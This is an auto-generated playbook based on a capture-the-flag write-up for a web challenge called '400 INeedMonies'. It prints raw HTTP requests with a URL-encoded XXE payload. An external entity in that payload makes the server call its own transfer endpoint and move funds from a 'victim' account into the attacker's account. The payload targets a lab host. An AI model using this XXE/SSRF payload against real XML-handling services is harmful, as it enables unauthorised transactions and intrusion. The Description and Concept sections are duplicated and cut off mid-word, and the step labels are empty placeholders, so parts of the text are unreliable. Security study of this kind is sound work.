# 400 INeedMonies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0D3038656A77A95A`
> Repository: jesusgavancho/CTF-Challenges
> Original path: WebHacking/400-INeedMonies/SOLUTION.md
> Source: https://github.com/jesusgavancho/CTF-Challenges/blob/9fb708d1b7a64ebc8309e3559b80d96915c6ada6/WebHacking/400-INeedMonies/SOLUTION.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** CTF Challenges
**Difficulty:** 

## Description

Solution ======== This challenge was the conclusion of a series of challenges, all connected together through a story, and so you need some information collected in the previous ones. The first step is to login in the application and understand how it works. You can login using the credentials nakemeigbo1@sapo.pt:h9AvhRDPDKSfxpBqfMer9FzD, obtained in the previous challenge. You also know, from other previous challenge, that your victim is bruce@shaydmail.org. Your account has already some balance, so you can use it to test the application. Transfer 1 bitcoin to bruce@shaydmail.org and notice the request being made: The xml parameter seens promissing. Here, url-decoded and with linebreaks for clarity: Playing with the XML to trigger an error message, for instance by deleting the . You get an error message showing some code: From this you infer the POST with the XML triggers a backend requ

## Concept

Solution ======== This challenge was the conclusion of a series of challenges, all connected together through a story, and so you need some information collected in the previous ones. The first step is to login in the application and understand how it works. You can login using the credentials nakemeigbo1@sapo.pt:h9AvhRDPDKSfxpBqfMer9FzD, obtained in the previous challenge. You also know, from other previous challenge, that your victim is bruce@shaydmail.org. Your account has already some balance, so you can use it to test the application. Transfer 1 bitcoin to bruce@shaydmail.org and notice the request being made: The xml parameter seens promissing. Here, url-decoded and with linebreaks for clarity: Playing with the XML to trigger an error message, for instance by deleting the . You get an error message showing some code: From this you infer the POST with the XML triggers a backend requ

## Objective

Reproduce the documented solution for 400 INeedMonies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
POST /operations.php HTTP/1.1
Host: localhost:8050
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.12; rv:49.0) Gecko/20100101 Firefox/49.0
Accept: */*
Accept-Language: pt,en-US;q=0.7,en;q=0.3
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Referer: http://localhost:8050/account.php
Content-Length: 253
Cookie: PHPSESSID=cda8441cc2e3122cfe048fcc587e0dff
DNT: 1
Connection: close

xml=%3C%3Fxml+version%3D'1.0'+encoding%3D'ISO-8859-1'%3F%3E%3Ctransfer%3E%3Cto%3Ebruce%40shaydmail.org%3C%2Fto%3E%3Cfrom%3Enakemeigbo1%40sapo.pt%3C%2Ffrom%3E%3Camount%3E1%3C%2Famount%3E%3Cid%3Ecda8441cc2e3122cfe048fcc587e0dff%3C%2Fid%3E%3C%2Ftransfer%3E

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:

    bruce@shaydmail.org
    nakemeigbo1@sapo.pt
    1
    cda8441cc2e3122cfe048fcc587e0dff

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```php
Error near line 20:

if (!account->get($from)) {
   throw new Exception('Invalid account');
}

// transfer between 2 accounts
$endpoint .= "/transfer.php?from=$from&to=$to&amount=$amount&id=$id";
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
POST /operations.php HTTP/1.1
Host: localhost:8050
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.12; rv:49.0) Gecko/20100101 Firefox/49.0
Accept: */*
Accept-Language: pt,en-US;q=0.7,en;q=0.3
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Referer: http://localhost:8050/account.php
Content-Length: 523
Cookie: PHPSESSID=cda8441cc2e3122cfe048fcc587e0dff
DNT: 1
Connection: close

xml=%3C%3Fxml%20version%3D%271.0%27%20encoding%3D%27ISO-8859-1%27%3F%3E%3C!DOCTYPE%20xxx%20%5B%3C!ENTITY%20xxe%20SYSTEM%20%22http%3A%2F%2Flocalhost%2Ftransfer.php%3Fto%3Dnakemeigbo1%40sapo.pt%26from%3Dbruce%40shaydmail.org%26amount%3D1000000%26id%3Dcda8441cc2e3122cfe048fcc587e0dff%22%20%3E%5D%3E%3Ctransfer%3E%3Ca%3E%26xxe%3B%3C%2Fa%3E%3Cto%3Ebruce%40shaydmail.org%3C%2Fto%3E%3Cfrom%3Enakemeigbo1%40sapo.pt%3C%2Ffrom%3E%3Camount%3E1%3C%2Famount%3E%3Cid%3Ecda8441cc2e3122cfe048fcc587e0dff%3C%2Fid%3E%3C%2Ftransfer%3E

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:

]>

    &xxe;
    bruce@shaydmail.org
    nakemeigbo1@sapo.pt
    1
    cda8441cc2e3122cfe048fcc587e0dff

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** success. Refresh to update your balance

## Source

- Repository: `jesusgavancho/CTF-Challenges`
- Path: `WebHacking/400-INeedMonies/SOLUTION.md`
- Commit: `9fb708d1b7a64ebc8309e3559b80d96915c6ada6`
- URL: https://github.com/jesusgavancho/CTF-Challenges/blob/9fb708d1b7a64ebc8309e3559b80d96915c6ada6/WebHacking/400-INeedMonies/SOLUTION.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
